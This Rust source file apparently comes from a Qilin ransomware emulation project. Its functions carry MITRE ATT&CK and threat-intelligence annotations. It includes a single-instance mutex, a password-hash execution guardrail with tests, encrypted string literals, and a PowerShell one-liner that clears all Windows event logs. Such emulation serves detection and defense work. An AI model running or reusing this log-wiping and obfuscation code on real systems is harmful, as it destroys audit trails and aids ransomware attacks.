use std::error::Error;
use std::process::exit;
use sha2::{Sha256, Digest};
use windows::{
    core::w,
    Win32::Foundation::{HANDLE, GetLastError, ERROR_ALREADY_EXISTS, ERROR_SUCCESS}, 
    Win32::System::Threading::CreateMutexW
};
use encryptliterals::{esl};
use crate::logging::{log_error, log_info};
use crate::proc::exec_program;

/**
 * mutex_check
 *      About:
 *          Attempts to create or access the Global\21eebd18-cffd-4fd5-ac27-962322291d31 mutex
 *          to ensure only one instance of the ransomware is running on the machine.
 *      Result:
 *          HANDLE or error. Will exit process if mutex aleady exists.
 *      MITRE ATT&CK Techniques:
 *          T1480.002: Execution Guardrails: Mutual Exclusion
 *      CTI:
 *          https://www.ahnlab.com/en/contents/content-center/35984
 */
pub fn mutex_check() -> Result<HANDLE, Box<dyn Error>> {
    let mutex_handle = unsafe {
        match CreateMutexW(None, false, w!("Global\\21eebd18-cffd-4fd5-ac27-962322291d31")) {
            Ok(handle) => handle,
            Err(_) => {
                match GetLastError() {
                    ERROR_ALREADY_EXISTS => {
                        println!("{}", esl!("Instance of Qilin already running! Exiting..."));
                        log_error(String::from(esl!("Instance of Qilin already running! Exiting...")));
                        exit(4);
                    },
                    other_error => {
                        Err(format!("{}{}", esl!("Unable to get mutex handle for process. CreateMutexW error code: "), other_error.0))?
                    }
                }
            }
        }
    };
    unsafe {
        match GetLastError() {
            ERROR_ALREADY_EXISTS => {
                log_error(String::from(esl!("Instance of Qilin already running! Exiting...")));
                println!("{}", esl!("Instance of Qilin already running! Exiting..."));
                exit(4);
            },
            ERROR_SUCCESS => {},
            other_error => {
                Err(format!("{}{}", esl!("Unable to get mutex handle for process. CreateMutexW error code: "), other_error.0))?
            }
        }
    }
    Ok(mutex_handle)
}

/**
 * clear_logs
 *      About:
 *          Uses PowerShell to clear Windows Event logs
 *      MITRE ATT&CK Techniques:
 *          T1059.001: Command and Scripting Interpreter: PowerShell
 *          T1685.005: Disable or Modify Tools: Clear Windows Event Logs 
 *      CTI:
 *          https://blog.talosintelligence.com/uncovering-qilin-attack-methods-exposed-through-multiple-cases/
 *          https://www.halcyon.ai/blog/new-qilin-b-ransomware-variant-boasts-enhanced-encryption-and-defense-evasion
 *          https://www.picussecurity.com/resource/blog/qilin-ransomware
 *          https://www.ahnlab.com/en/contents/content-center/35984
 */
pub fn clear_logs() {
    // uses Powershell command to wipe Windows Event Logs
    let log_clear = exec_program(&format!("{}", esl!("powershell.exe")), &format!("{}", esl!("Get-WinEvent -ListLog * | Where-Object {$_.RecordCount} | ForEach-Object {[System.Diagnostics.Eventing.Reader.EventLogSession]::GlobalSession.ClearLog($_.LogName)}")));
    if log_clear.is_err() {
        log_error(format!("{}{:?}", esl!("Encountered error while attempting to clear Event Logs: "), log_clear));
    }
    else if log_clear.is_ok() {
        log_info(format!("{}{:?}", esl!("Clear Event Logs OK. Output: "), log_clear));
    }
}

/**
 * verify_password
 *      About:
 *          Verifies that the SHA256 hash of the provided password matches the expected hash.
 *          This check determines whether or not to continue execution of the ransomware.
 *      Result:
 *          boolean indicating whether or not the provided password's SHA256 hash matches the
 *          expected value.
 *      MITRE ATT&CK Techniques:
 *          T1480: Execution Guardrails
 *      CTI:
 *          https://www.trendmicro.com/en_us/research/25/j/agenda-ransomware-deploys-linux-variant-on-windows-systems.html
 *          https://www.picussecurity.com/resource/blog/qilin-ransomware
 *          https://www.ahnlab.com/en/contents/content-center/35984
 */
pub fn verify_password(password: &String) -> bool {
    // Expected password: PLEASEEEEE!!!!!!
    // Expected hash: 4017a9d828d03ff3f9378dae169a364754417349c4ab55a5922edab93bb79e69
    let pw_hash = Sha256::digest(password.clone().into_bytes());
    let hash_slice = pw_hash.as_slice();
    let expected_hash = [
        0x40u8,0x17u8,0xa9u8,0xd8u8,0x28u8,0xd0u8,0x3fu8,0xf3u8,
        0xf9u8,0x37u8,0x8du8,0xaeu8,0x16u8,0x9au8,0x36u8,0x47u8,
        0x54u8,0x41u8,0x73u8,0x49u8,0xc4u8,0xabu8,0x55u8,0xa5u8,
        0x92u8,0x2eu8,0xdau8,0xb9u8,0x3bu8,0xb7u8,0x9eu8,0x69u8
    ];
    return hash_slice == expected_hash;
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_verify_password() {
        assert!(verify_password(&"PLEASEEEEE!!!!!!".to_string()), "Expected password to succeed");
        assert!(!verify_password(&"PLEASEEEEE!!!!!".to_string()), "Expected password to fail");
        assert!(!verify_password(&"please!!!!!!".to_string()), "Expected password to fail");
        assert!(!verify_password(&"incorrect123".to_string()), "Expected password to fail");
    }
}
